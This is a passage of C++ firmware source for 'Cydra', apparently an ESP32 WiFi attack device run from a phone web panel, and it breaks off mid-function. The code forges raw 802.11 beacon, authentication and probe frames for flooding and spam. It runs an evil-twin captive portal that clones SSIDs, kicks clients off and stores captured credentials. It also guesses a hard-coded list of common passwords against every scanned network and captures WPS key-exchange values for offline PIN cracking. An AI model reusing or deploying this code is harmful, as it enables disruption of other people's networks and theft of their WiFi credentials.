// webui.cpp - phone control panel for Cydra.
//
// The dashboard lives on port 8080 so the captive portal can own port 80 at
// the same time. Everything the device menu can do is reachable from here:
// scan, deauth, beacon, auth/probe loads, recon, portal test, credential test,
// WPS scan/capture, credentials, brightness, password and reboot.
//
// The portal takes over the soft-AP name while it runs, so the phone has to
// rejoin the cloned SSID and then open 192.168.4.1:8080 again. That is the
// price of a single radio; the dashboard stays up across the switch.

#include "webui.h"

#include <Arduino.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <SD.h>
#include <SPI.h>
#include <WebServer.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_wps.h>

#include "config.h"
#include "ui.h"
#include "wifi_tests.h"

namespace webui {
namespace {

// --------------------------------------------------------------------------
// shared state
// --------------------------------------------------------------------------
enum Mode {
  M_IDLE,
  M_DEAUTH_ALL,
  M_DEAUTH_AP,
  M_BEACON,
  M_AUTH,
  M_PROBE_LOAD,
  M_RECON_PROBE,
  M_RECON_CHAN,
  M_RECON_IDS,
  M_PORTAL
};

struct ScanEntry {
  char ssid[33];
  uint8_t bssid[6];
  uint8_t ch;
  int8_t rssi;
  bool open;
};

struct Visitor {
  uint32_t ip;
  uint8_t os;
  uint32_t last;
  bool done;
};

struct WpsAp {
  char ssid[33];
  uint8_t bssid[6];
  uint8_t ch;
  int8_t rssi;
  uint8_t flags;
  bool selected;
};

Mode gMode = M_IDLE;
String gMsg = "idle";
uint32_t gStarted = 0;
uint16_t gSeq = 0;
uint16_t gBaitIdx = 0;
uint32_t gSent = 0;
uint8_t gTarget[6];
uint8_t gTargetCh = 6;
char gTargetSsid[33] = {0};

ScanEntry gScan[24];
int gScanCount = 0;
bool gScanPending = false;
bool gApOn = false;
UI *gUi = nullptr;
uint32_t gWpsScanT0 = 0;
uint8_t gWpsScanCh = 1;

volatile uint16_t gProbes = 0;
volatile uint16_t gDeauthFrames = 0;
volatile uint16_t gDisassocFrames = 0;
volatile uint16_t gChFrames[14] = {0};

// portal
bool gPortalOn = false;
String gPortalSsid;
uint16_t gPortalHits = 0;
Visitor gVisitors[6];
int gVisitorCount = 0;
bool gPortalDisassoc = true;
uint32_t gLastDisassoc = 0;
uint32_t gPortalPauseUntil = 0;
uint16_t gPortalLastHits = 0;
uint8_t gPortalPrevSta = 0;
uint8_t gPortalCh = 0;
uint8_t gPortalBssid[6] = {0};
uint8_t gPortalOwnMac[6] = {0};
uint8_t gPortalStaMac[ESP_WIFI_MAX_CONN_NUM][6] = {{0}};
uint8_t gPortalStaCount = 0;
uint8_t gPortalSeenMac[12][6] = {{0}};
uint8_t gPortalSeenCount = 0;
// Exact-BSSID clones cannot tell a joiner from a real-AP client by sniffer;
// hold newly seen candidates briefly so a phone joining us can finish first.
uint8_t gPortalFreshMac[16][6] = {{0}};
uint32_t gPortalFreshAt[16] = {0};
uint8_t gPortalFreshCount = 0;
uint8_t gPortalKickCursor = 0;
bool gDnsOk = false;
uint32_t gDnsRetryAt = 0;
int8_t gPrevTxPower = 78;
bool gTxPowerSaved = false;
bool gRadioPrefsSaved = false;
wifi_ps_type_t gPrevSleep = WIFI_PS_NONE;
bool gPrevReconnect = true;
bool gPortalReq = false;
bool gPortalStopReq = false;
int gPortalReqIdx = 0;
int gPortalReqTwin = 0;
volatile bool gPortalStaEvent = false;
esp_ip4_addr_t gPortalOldDns = {};
bool gPortalDnsSaved = false;

// screen effects driven from the phone panel
uint8_t gFx = 0;  // 0 off, 1 globe, 2 radar, 3 colour wash
bool gFxRestore = false;
float gFxAng = 0.0f;
int gFxStep = 0;
bool gSdOk = false;
bool gSdTried = false;
uint32_t gSdTriedAt = 0;
uint32_t gStopAt = 0;
String gPairCode;   // 4-digit code printed on the panel; the dashboard needs it
uint8_t gControlCh = 6;
uint8_t gDefaultApMac[6] = {0};
bool gDefaultMacValid = false;

bool sdMount() {
  if (gSdOk) return true;
  // Do not cache a failed mount forever: the user may insert the card after
  // the panel was opened. Retry at most every 1.5 s.
  if (gSdTried && millis() - gSdTriedAt < 1500) return false;
  gSdTried = true;
  gSdTriedAt = millis();
  static SPIClass sdSPI(VSPI);
  sdSPI.begin(18, 19, 23, 5);
  gSdOk = SD.begin(5, sdSPI, 4000);
  if (!gSdOk) SD.end();
  return gSdOk;
}

uint16_t hsv(uint8_t h, uint8_t v) {
  uint8_t region = h / 43;
  uint8_t rem = (uint8_t)((h - region * 43) * 6);
  uint8_t up = v;
  uint8_t down = (uint8_t)(((uint16_t)v * (255 - rem)) / 255);
  uint8_t r = 0, g = 0, b = 0;
  switch (region) {
    case 0: r = up; g = down; break;
    case 1: r = down; g = up; break;
    case 2: g = up; b = down; break;
    case 3: g = down; b = up; break;
    case 4: r = down; b = up; break;
    default: r = up; b = down; break;
  }
  return ((uint16_t)(r & 0xF8) << 8) | ((uint16_t)(g & 0xFC) << 3) | (b >> 3);
}

void fxFrame(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int top = HEADER_H, bot = t.height() - FOOTER_H;
  int H = bot - top;
  if (gFx == 1) {
    t.fillRect(0, top, W, H, C_BG);
    for (int i = 0; i < 22; i++) {
      int x = (i * 97 + (int)(gFxAng * 11)) % W;
      int y = top + 2 + (i * 61) % (H - 4);
      t.drawPixel(x, y, t.color565(0, 36 + (i % 3) * 18, 0));
    }
    ui.globe(W / 2, top + H / 2, (W < H ? W : H) / 3 - 6, gFxAng, C_GREEN);
    gFxAng += 0.09f;
  } else if (gFx == 2) {
    int cx = W / 2, cy = top + H / 2, r = (W < H ? W : H) / 2 - 16;
    t.fillRect(0, top, W, H, C_BG);
    for (int i = 1; i <= 4; i++)
      t.drawCircle(cx, cy, r * i / 4, i == 4 ? C_GREEN_DIM : C_PANEL2);
    t.drawFastHLine(cx - r, cy, 2 * r, C_PANEL2);
    t.drawFastVLine(cx, cy - r, 2 * r, C_PANEL2);
    for (int k = 0; k < 20; k++) {
      float a = gFxAng - k * 0.045f;
      uint16_t c = k == 0 ? C_GREEN : (k < 7 ? C_GREEN_DIM : C_PANEL2);
      t.drawLine(cx, cy, cx + (int)(cosf(a) * r), cy + (int)(sinf(a) * r), c);
    }
    for (int i = 0; i < 3; i++) {
      float a = gFxAng * 0.7f + i * 2.1f;
      int rr = r / 3 + (i * 17) % (r * 2 / 3);
      t.fillCircle(cx + (int)(cosf(a) * rr), cy + (int)(sinf(a) * rr), 2,
                   i == 0 ? C_AMBER : C_GREEN);
    }
    gFxAng += 0.10f;
  } else if (gFx == 3) {
    int band = H / 12;
    for (int i = 0; i < 12; i++) {
      int y0 = top + i * band;
      int y1 = (i == 11) ? bot : top + (i + 1) * band;
      t.fillRect(0, y0, W, y1 - y0, hsv((uint8_t)(gFxStep * 3 + i * 12), 255));
    }
    for (int i = 0; i < 5; i++) {
      int x = (gFxStep * (3 + i) * 7) % W;
      int y = top + (gFxStep * (2 + i) * 5) % H;
      t.fillCircle(x, y, 6 + i * 3, C_BG);
    }
    gFxStep++;
  }
}


// credential test
enum PtState { PT_OFF, PT_RUN, PT_DONE };
PtState gPt = PT_OFF;
int gPtAp = 0;
int gPtKey = 0;
int gPtStarted = -1;
int gPtTried = 0;
int gPtOk = 0;
uint32_t gPtAt = 0;
String gPtLog;

// wps
enum WpsState { WPS_OFF, WPS_SCAN, WPS_RUN, WPS_DONE };
WpsState gWpsState = WPS_OFF;
WpsAp gWps[16];
int gWpsCount = 0;
portMUX_TYPE gWpsMux = portMUX_INITIALIZER_UNLOCKED;
String gWpsSsid;
String gPtFail;
uint8_t gWpsMsg = 0;
char gPkeHex[2 * 192 + 1] = {0};
char gPkrHex[2 * 192 + 1] = {0};
char gEnHex[2 * 32 + 1] = {0};
char gRnHex[2 * 32 + 1] = {0};
uint16_t gPkeLen = 0, gPkrLen = 0, gEnLen = 0, gRnLen = 0;
uint32_t gWpsAt = 0;

WebServer server(8080);
WebServer portal(80);
DNSServer dns;

// --------------------------------------------------------------------------
// helpers
// --------------------------------------------------------------------------
String jsonEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  const size_t n = in.length();
  for (size_t i = 0; i < n; i++) {
    uint8_t c = (uint8_t)in[i];
    if (c == '"' || c == '\\') {
      out += '\\';
      out += (char)c;
    } else if (c == '\n') {
      out += "\\n";
    } else if (c < 0x20) {
      continue;
    } else if (c < 0x80) {
      out += (char)c;
    } else {
      // Validate UTF-8 (e.g. SSID bytes) so the JSON stays parseable on JS.
      int len = 0;
      if ((c & 0xE0) == 0xC0) len = 2;
      else if ((c & 0xF0) == 0xE0) len = 3;
      else if ((c & 0xF8) == 0xF0) len = 4;
      bool ok = len > 0 && i + (size_t)len <= n;
      if (ok) {
        uint32_t cp = c & (0xFF >> (len + 1));
        for (int k = 1; k < len; k++) {
          uint8_t b = (uint8_t)in[i + k];
          if ((b & 0xC0) != 0x80) { ok = false; break; }
          cp = (cp << 6) | (b & 0x3F);
        }
        if (ok && ((len == 2 && cp < 0x80) || (len == 3 && cp < 0x800) ||
                   (len == 4 && cp < 0x10000) || cp > 0x10FFFF ||
                   (cp >= 0xD800 && cp <= 0xDFFF)))
          ok = false;
      }
      if (ok) {
        out += in.substring(i, i + len);
        i += len - 1;
      } else {
        out += '?';
        while (i + 1 < n && ((uint8_t)in[i + 1] & 0xC0) == 0x80) i++;
      }
    }
  }
  return out;
}

bool parseUIntArg(const String &s, int &out) {
  if (!s.length() || s.length() > 5) return false;
  for (size_t i = 0; i < s.length(); i++)
    if (s[i] < '0' || s[i] > '9') return false;
  out = s.toInt();
  return true;
}

void randomMac(uint8_t *m) {
  m[0] = 0x02;
  for (int i = 1; i < 6; i++) m[i] = (uint8_t)esp_random();
}

void saveCred(const String &ssid, const String &pass) {
  Preferences p;
  if (!p.begin("cydsavedLogins", false)) return;
  String log = p.getString("log", "");
  log += ssid + " | " + pass + "\n";
  if (log.length() > 3500) {
    int cut = log.indexOf('\n', log.length() - 3000);
    log = cut >= 0 ? log.substring(cut + 1) : log.substring(log.length() - 3000);
  }
  p.putString("log", log);
  p.end();
}

String readWebPass() {
  Preferences p;
  String v = "cydra123";
  if (p.begin("cydweb", true)) {
    v = p.getString("pass", "cydra123");
    p.end();
  }
  while (v.length() < 8) v += '0';
  return v;
}

// --------------------------------------------------------------------------
// frame engines
// --------------------------------------------------------------------------
void IRAM_ATTR webSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = p->payload;
  if (p->rx_ctrl.sig_len < 24) return;
  uint8_t st = (f[0] >> 4) & 0x0F;
  uint8_t typ = (f[0] >> 2) & 0x03;
  if (typ == 0 && st == 4) {
    if (gProbes < 60000) gProbes++;
  } else if (typ == 0 && st == 12) {
    if (gDeauthFrames < 60000) gDeauthFrames++;
  } else if (typ == 0 && st == 10) {
    if (gDisassocFrames < 60000) gDisassocFrames++;
  }
  int ch = p->rx_ctrl.channel;
  if (ch >= 1 && ch <= 13) gChFrames[ch]++;
}

void stopAll();

void reconStart(Mode m) {
  stopAll();
  wifi_tests::sniffStop();
  esp_wifi_set_promiscuous(false);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(webSniffer);
  esp_wifi_set_promiscuous(true);
  gProbes = 0;
  gDeauthFrames = 0;
  gDisassocFrames = 0;
  memset((void *)gChFrames, 0, sizeof(gChFrames));
  gMode = m;
}

void sendAuthFrame() {
  uint8_t f[30] = {0xB0, 0x00, 0x00, 0x00};
  memset(f + 4, 0xFF, 6);
  uint8_t mac[6];
  randomMac(mac);
  memcpy(f + 10, mac, 6);
  memcpy(f + 16, mac, 6);
  f[22] = (uint8_t)(gSeq & 0xFF);
  f[23] = (uint8_t)(gSeq >> 8);
  gSeq += 0x10;
  f[24] = 0x00;
  f[25] = 0x00;
  f[26] = 0x01;
  f[27] = 0x00;
  f[28] = 0x00;
  f[29] = 0x00;
  esp_wifi_80211_tx(WIFI_IF_AP, f, sizeof(f), true);
}

const char *kBait[] = {
    "Free_WiFi", "FBI_VAN", "Pretty_Fly_For_A_WiFi", "Get_Your_Own_WiFi",
    "404_Not_Found", "Skynet_Global", "Not_A_Bomb", "Loading_Please_Wait",
    "Wu_Tang_LAN", "LAN_of_the_Dead", "Click_Here_For_Virus", "IP_Freely",
    "Nice_Try_FBI", "Totally_Legit_AP", "Free_WiFi_Trust_Me",
    "Router_McRouterface", "ماعندك نت", "شبكة الشحادين", "نت مجاني",
    "بلا نت"};
const int kBaitCount = sizeof(kBait) / sizeof(kBait[0]);

void sendBeacon(const char *ssid, uint8_t ch) {
  uint8_t src[6] = {0x02, 0x00, 0x00, 0xA0, 0x00, 0x01};
  src[3] = (uint8_t)(esp_random() & 0xFF);
  src[4] = (uint8_t)(esp_random() & 0xFF);
  src[5] = (uint8_t)(esp_random() & 0xFF);
  uint8_t f[128];
  uint8_t *p = f;
  *p++ = 0x80;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0xFF, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0, 8);
  p += 8;
  *p++ = 0x64;
  *p++ = 0x00;
  *p++ = 0x21;
  *p++ = 0x00;
  size_t sl = strlen(ssid);
  if (sl > 32) sl = 32;
  *p++ = 0x00;
  *p++ = (uint8_t)sl;
  memcpy(p, ssid, sl);
  p += sl;
  *p++ = 0x01;
  *p++ = 0x08;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8B;
  *p++ = 0x96;
  *p++ = 0x0C;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;
  *p++ = 0x03;
  *p++ = 0x01;
  *p++ = ch;
  *p++ = 0x32;
  *p++ = 0x04;
  *p++ = 0x0C;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;
  *p++ = 0xDD;
  *p++ = 0x0A;
  *p++ = 0x00;
  *p++ = 0x50;
  *p++ = 0xF2;
  *p++ = 0x04;
  *p++ = 0x10;
  *p++ = 0x01;
  *p++ = 0x02;
  *p++ = 0x03;
  *p++ = 0x04;
  *p++ = 0x05;
  esp_err_t terr = esp_wifi_80211_tx(WIFI_IF_STA, f, p - f, true);
  if (terr != ESP_OK) terr = esp_wifi_80211_tx(WIFI_IF_AP, f, p - f, true);
  if (terr == ESP_OK) gSent++;
}

uint8_t curChannel();

void sendProbeLoadFrame() {
  uint8_t mac[6];
  randomMac(mac);
  uint8_t f[64];
  uint8_t *p = f;
  *p++ = 0x40;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0xFF, 6);
  p += 6;
  memcpy(p, mac, 6);
  p += 6;
  memset(p, 0xFF, 6);
  p += 6;
  *p++ = (uint8_t)(gSeq & 0xFF);
  *p++ = (uint8_t)(gSeq >> 8);
  const char *ssid = kBait[gBaitIdx % kBaitCount];
  gBaitIdx = (gBaitIdx + 7) % kBaitCount;
  size_t sl = strlen(ssid);
  const int kMaxSsid = (int)sizeof(f) - 39;
  if ((int)sl > kMaxSsid) sl = (size_t)kMaxSsid;
  *p++ = 0x00;
  *p++ = (uint8_t)sl;
  memcpy(p, ssid, sl);
  p += sl;
  *p++ = 0x01;
  *p++ = 0x08;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8B;
  *p++ = 0x96;
  *p++ = 0x0C;
  *p++ = 0x12;
  *p++ = 0x18;
  *p++ = 0x24;
  *p++ = 0x03;
  *p++ = 0x01;
  *p++ = curChannel();
  gSeq += 0x10;
  if (esp_wifi_80211_tx(WIFI_IF_AP, f, p - f, true) == ESP_OK) gSent++;
}

uint8_t gHop = 1;
uint32_t gHopAt = 0;
bool gHopAway = false;
static uint8_t gPeekCh = 0;  // last peeked channel; advances across 1..13
static uint8_t gHomeCh = 0;  // channel the control AP is actually on while busy
static bool gWasBusy = false;

uint8_t curChannel() {
  uint8_t ch = 0;
  wifi_second_chan_t sec = WIFI_SECOND_CHAN_NONE;
  if (esp_wifi_get_channel(&ch, &sec) == ESP_OK && ch >= 1 && ch <= 13)
    return ch;
  return gHop;
}

static void syncHop() {
  gHop = curChannel();
  gHopAt = millis();
}

void ptReset();
void wpsPixieStop();
void wpsScanStop(const char *msg);
void portalStop();
void restorePortalRadioPrefs() {
  if (gTxPowerSaved) {
    esp_wifi_set_max_tx_power(gPrevTxPower);
    gTxPowerSaved = false;
  }
  if (gRadioPrefsSaved) {
    WiFi.setSleep(gPrevSleep);
    WiFi.setAutoReconnect(gPrevReconnect);
    gRadioPrefsSaved = false;
  }
}
static void restorePortalDns() {
  if (!gPortalDnsSaved) return;
  gPortalDnsSaved = false;
  esp_netif_t *apNetif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
  if (!apNetif) return;
  esp_err_t e = esp_netif_dhcps_stop(apNetif);
  if (e != ESP_OK && e != ESP_ERR_ESP_NETIF_DHCP_ALREADY_STOPPED) return;
  esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_SET,
                         ESP_NETIF_DOMAIN_NAME_SERVER, &gPortalOldDns,
                         sizeof(gPortalOldDns));
  esp_netif_dhcps_start(apNetif);
}
void stopAll() {
  if (gPortalOn) portalStop();
  gMode = M_IDLE;
  gStopAt = millis();
  if (gPt != PT_OFF) ptReset();
  if (gWpsState == WPS_RUN) wpsPixieStop();
  if (gWpsState == WPS_SCAN) wpsScanStop(nullptr);
  gFx = 0;
  gFxRestore = true;
  wifi_tests::sniffStop();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  restorePortalRadioPrefs();
  if (gApOn && !gPortalOn) {
    WiFi.mode(WIFI_AP);
    esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
  }
  syncHop();
}

// --------------------------------------------------------------------------
// Hopping retunes the radio; an active softAP follows the retune and drops
// the phone. Only hop while nobody is associated to the dashboard AP.
static bool apBusy() {
  return gApOn && WiFi.softAPgetStationNum() > 0;
}

// One radio cannot serve two channels at once. With no client on the control
// AP the sweep hops normally; with a phone connected the AP dwells on its home
// channel and only peeks at the next channel briefly, so the dashboard stays
// associated while still covering every channel in turn.
static void webHop(uint32_t periodMs, uint32_t offMs) {
  if (gPortalOn) return;  // the portal owns the radio and pins its channel
  uint32_t now = millis();
  bool busy = apBusy();
  if (!busy) {
    gWasBusy = false;
    gHomeCh = 0;
    gHopAway = false;
    if (now - gHopAt < periodMs) return;
    gHopAt = now;
    gHop = (gHop >= 13) ? 1 : gHop + 1;
    esp_wifi_set_channel(gHop, WIFI_SECOND_CHAN_NONE);
    return;
  }
  if (!gWasBusy) {
    // The phone may have joined while a no-client hop parked the AP off its
    // original softAP channel; park on the channel it actually joined.
    gWasBusy = true;
    gHomeCh = curChannel();
  }
  if (gHopAway) {
    if (now - gHopAt < offMs) return;
    gHopAt = now;
    gHop = gHomeCh;
    esp_wifi_set_channel(gHomeCh, WIFI_SECOND_CHAN_NONE);
    gHopAway = false;
    return;
  }
  uint32_t park = periodMs < 280 ? 280 : periodMs;
  if (now - gHopAt < park) return;
  gHopAt = now;
  uint8_t ch = gPeekCh ? gPeekCh : gHomeCh;
  do {
    ch = (ch >= 13) ? 1 : ch + 1;
  } while (ch == gHomeCh);
  gPeekCh = ch;
  gHop = ch;
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  gHopAway = true;
}

// credential test state machine
// --------------------------------------------------------------------------
const char *kKeys[] = {"12345678",   "123456789", "1234567890", "password",
                       "password1",  "qwerty123", "11111111",   "00000000",
                       "admin123",   "1234abcd",  "12345678a",  "internet"};
const int kKeyCount = sizeof(kKeys) / sizeof(kKeys[0]);

void ptLeaveSta() {
  WiFi.disconnect(false, true);
  if (gApOn) WiFi.mode(WIFI_AP);
  if (gApOn) {
    esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
    syncHop();
  }
}

void ptReset() {
  gPt = PT_OFF;
  gPtAp = 0;
  gPtKey = 0;
  gPtTried = 0;
  gPtOk = 0;
  gPtLog = "";
  gPtStarted = -1;
  gPtFail = "";
  ptLeaveSta();
}

void ptStart() {
  if (gScanCount == 0) {
    gPtLog = "scan networks first";
    gPt = PT_DONE;
    return;
  }
  stopAll();
  if (gApOn) WiFi.mode(WIFI_AP_STA);
  Preferences failPrefs;
  if (failPrefs.begin("cydpasstest", true)) {
    gPtFail = failPrefs.getString("fail", "");
    failPrefs.end();
  } else {
    gPtFail = "";
  }
  gPt = PT_RUN;
  gPtAp = 0;
  gPtKey = 0;
  gPtTried = 0;
  gPtOk = 0;
  gPtLog = "";
  gPtStarted = -1;
  gPtAt = millis();
}

bool ptFailHas(const char *k) {
  int st = 0;
  while (st < (int)gPtFail.length()) {
    int en = gPtFail.indexOf(',', st);
    if (en < 0) en = gPtFail.length();
    if (gPtFail.substring(st, en) == k) return true;
    st = en + 1;
  }
  return false;
}

void ptFailAdd(const char *k) {
  if (ptFailHas(k)) return;
  if (gPtFail.length()) gPtFail += ",";
  gPtFail += k;
  while (gPtFail.length() > 400) {
    int c = gPtFail.indexOf(',');
    if (c < 0) { gPtFail = ""; break; }
    gPtFail = gPtFail.substring(c + 1);
  }
  Preferences p;
  if (p.begin("cydpasstest", false)) {
    p.putString("fail", gPtFail);
    p.end();
  }
}

void ptStep() {
  if (gPt != PT_RUN) return;
  if (gPtAp >= gScanCount) {
    gPt = PT_DONE;
    ptLeaveSta();
    return;
  }
  if (strcmp(gScan[gPtAp].ssid, "(hidden)") == 0) {
    gPtAp++;
    gPtKey = 0;
    gPtStarted = -1;
    return;
  }
  ScanEntry &ap = gScan[gPtAp];
  char bkey[13];
  snprintf(bkey, sizeof(bkey), "%02X%02X%02X%02X%02X%02X", ap.bssid[0],
           ap.bssid[1], ap.bssid[2], ap.bssid[3], ap.bssid[4], ap.bssid[5]);
  if (ptFailHas(bkey)) {
    gPtAp++;
    gPtKey = 0;
    gPtStarted = -1;
    return;
  }
  const bool open = ap.open;
  const int key = gPtAp * 100 + gPtKey;
  if (gPtStarted != key) {
    gPtStarted = key;
    gPtTried++;
    WiFi.disconnect(false, true);
    const char *pass = open ? nullptr : kKeys[gPtKey];
    WiFi.begin(ap.ssid, pass, ap.ch, ap.bssid);
    gPtAt = millis();
    return;
  }
  if (WiFi.status() == WL_CONNECTED) {
    String found = String(ap.ssid) + " = " +
                   (open ? String("(open)") : String(kKeys[gPtKey]));
    gPtOk++;
    if (gPtLog.length() < 1500) gPtLog += found + "\n";
    saveCred(String(ap.ssid), open ? String("(open)") : String(kKeys[gPtKey]));
    wifi_tests::railPush(ap.ssid, open ? "(open)" : kKeys[gPtKey]);
    WiFi.disconnect(false, true);
    gPtAp++;
    gPtKey = 0;
    gPtStarted = -1;
    return;
  }
  const uint32_t limit = open ? 3500 : 6500;
  if (millis() - gPtAt > limit) {
    WiFi.disconnect(false, true);
    if (open) {
      ptFailAdd(bkey);
      gPtAp++;
      gPtKey = 0;
    } else {
      gPtKey++;
      if (gPtKey >= kKeyCount) {
        ptFailAdd(bkey);
        gPtKey = 0;
        gPtAp++;
      }
    }
    gPtStarted = -1;
    gPtAt = millis();
  }
}

// --------------------------------------------------------------------------
// wps scan + capture
// --------------------------------------------------------------------------
// Runs inside the WiFi task from a promiscuous callback: fixed buffers only,
// no String, no heap, no flash calls.
void IRAM_ATTR wpsStore(const uint8_t *f, int len, int8_t rssi, uint8_t ch) {
  if (len < 40) return;
  const uint8_t *bssid = f + 16;
  uint8_t flags = 0;
  bool hasWps = false;
  int off = 36;
  while (off + 2 <= len) {
    uint8_t id = f[off];
    uint8_t il = f[off + 1];
    if (off + 2 + il > len) break;
    if (id == 0xDD && il >= 5 && f[off + 2] == 0x00 && f[off + 3] == 0x50 &&
        f[off + 4] == 0xF2 && f[off + 5] == 0x04) {
      hasWps = true;
      flags = f[off + 6];
      break;
    }
    off += 2 + il;
  }
  if (!hasWps) return;
  char ssid[33] = {0};
  int nl = 0;
  if (len > 38 && f[36] == 0x00) {
    nl = f[37];
    if (nl > 32) nl = 32;
    if (38 + nl > len) nl = 0;
    if (nl > 0) memcpy(ssid, f + 38, nl);
  }
  if (nl == 0) return;  // hidden SSID: nothing useful to list or target
  ssid[nl] = 0;
  // Sanitize control bytes only so UTF-8 SSIDs survive intact.
  for (int i = 0; i < nl; i++) {
    uint8_t c = (uint8_t)ssid[i];
    if (c < 0x20 || c == 0x7F) ssid[i] = '.';
  }
  portENTER_CRITICAL_ISR(&gWpsMux);
  for (int i = 0; i < gWpsCount; i++) {
    if (memcmp(gWps[i].bssid, bssid, 6) == 0) {
      portEXIT_CRITICAL_ISR(&gWpsMux);
      return;
    }
  }
  if (gWpsCount < 16) {
    WpsAp &w = gWps[gWpsCount];
    memcpy(w.ssid, ssid, sizeof(w.ssid));
    memcpy(w.bssid, bssid, 6);
    w.ch = ch;
    w.rssi = rssi;
    w.flags = flags;
    w.selected = false;
    gWpsCount++;
  }
  portEXIT_CRITICAL_ISR(&gWpsMux);
}

void IRAM_ATTR wpsScanCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 40) return;
  if (((f[0] >> 4) & 0x0F) != 8) return;  // beacons only
  wpsStore(f, len, p->rx_ctrl.rssi, p->rx_ctrl.channel);
}

int wpsCount() {
  portENTER_CRITICAL(&gWpsMux);
  int n = gWpsCount;
  portEXIT_CRITICAL(&gWpsMux);
  return n;
}

bool wpsGet(int idx, WpsAp &out) {
  bool ok = false;
  portENTER_CRITICAL(&gWpsMux);
  if (idx >= 0 && idx < gWpsCount) {
    memcpy(&out, &gWps[idx], sizeof(WpsAp));
    ok = true;
  }
  portEXIT_CRITICAL(&gWpsMux);
  return ok;
}

void wpsScanStop(const char *msg) {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  if (gApOn) {
    esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
    syncHop();
  }
  gWpsState = WPS_DONE;
  if (msg) gMsg = msg;
}

void collectScan(int found) {
  gScanCount = 0;
  for (int i = 0; i < found && gScanCount < 24; i++) {
    ScanEntry &e = gScan[gScanCount];
    String ss = WiFi.SSID(i);
    snprintf(e.ssid, sizeof(e.ssid), "%s", ss.length() ? ss.c_str() : "(hidden)");
    const uint8_t *b = WiFi.BSSID(i);
    if (b) memcpy(e.bssid, b, 6);
    else memset(e.bssid, 0, 6);
    e.ch = (uint8_t)WiFi.channel(i);
    e.rssi = (int8_t)WiFi.RSSI(i);
    e.open = (WiFi.encryptionType(i) == WIFI_AUTH_OPEN);
    gScanCount++;
  }
  WiFi.scanDelete();
  gScanPending = false;
}

void wpsScanBegin() {
  stopAll();
  portENTER_CRITICAL(&gWpsMux);
  gWpsCount = 0;
  portEXIT_CRITICAL(&gWpsMux);
  gWpsState = WPS_SCAN;
  gWpsMsg = 0;
  gWpsScanT0 = millis();
  gWpsScanCh = 1;
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  WiFi.mode(WIFI_AP_STA);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(wpsScanCb);
  esp_wifi_set_promiscuous(true);
  if (apBusy()) {
    // Phone on the control AP: dwell on its channel, only peek while scanning.
    gWasBusy = true;
    gHomeCh = curChannel();
    syncHop();
  } else {
    esp_wifi_set_channel(gWpsScanCh, WIFI_SECOND_CHAN_NONE);
  }
}

static void IRAM_ATTR hexInto(const uint8_t *d, int max, char *out,
                              uint16_t &outLen) {
  int n = max > 192 ? 192 : max;
  for (int k = 0; k < n; k++) {
    uint8_t hi = (d[k] >> 4) & 0x0F;
    uint8_t lo = d[k] & 0x0F;
    out[k * 2] = (char)(hi < 10 ? '0' + hi : 'a' + hi - 10);
    out[k * 2 + 1] = (char)(lo < 10 ? '0' + lo : 'a' + lo - 10);
  }
  out[n * 2] = 0;
  outLen = (uint16_t)(n * 2);
}

// Runs inside the WiFi task from a promiscuous callback: fixed buffers only,
// no String, no heap, no flash calls.
void IRAM_ATTR parseWsc(const uint8_t *d, int len) {
  for (int i = 0; i + 4 <= len; i++) {
    uint16_t id = ((uint16_t)d[i] << 8) | d[i + 1];
    uint16_t l = ((uint16_t)d[i + 2] << 8) | d[i + 3];
    if (i + 4 + l > len) continue;
    if (id == 0x1022 && l >= 1) {
      uint8_t m = d[i + 4];
      gWpsMsg |= (uint8_t)(1 << (m & 7));
    } else if (id == 0x103C && l > 2) {
      hexInto(d + i + 4, l, gPkeHex, gPkeLen);
    } else if (id == 0x101A && l > 0) {
      hexInto(d + i + 4, l > 32 ? 32 : l, gEnHex, gEnLen);
    } else if (id == 0x101B && l > 0) {
      hexInto(d + i + 4, l > 32 ? 32 : l, gRnHex, gRnLen);
    } else if (id == 0x1021 && l > 0) {
      hexInto(d + i + 4, l, gPkrHex, gPkrLen);
    }
  }
}

void IRAM_ATTR wpsCapCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA) return;
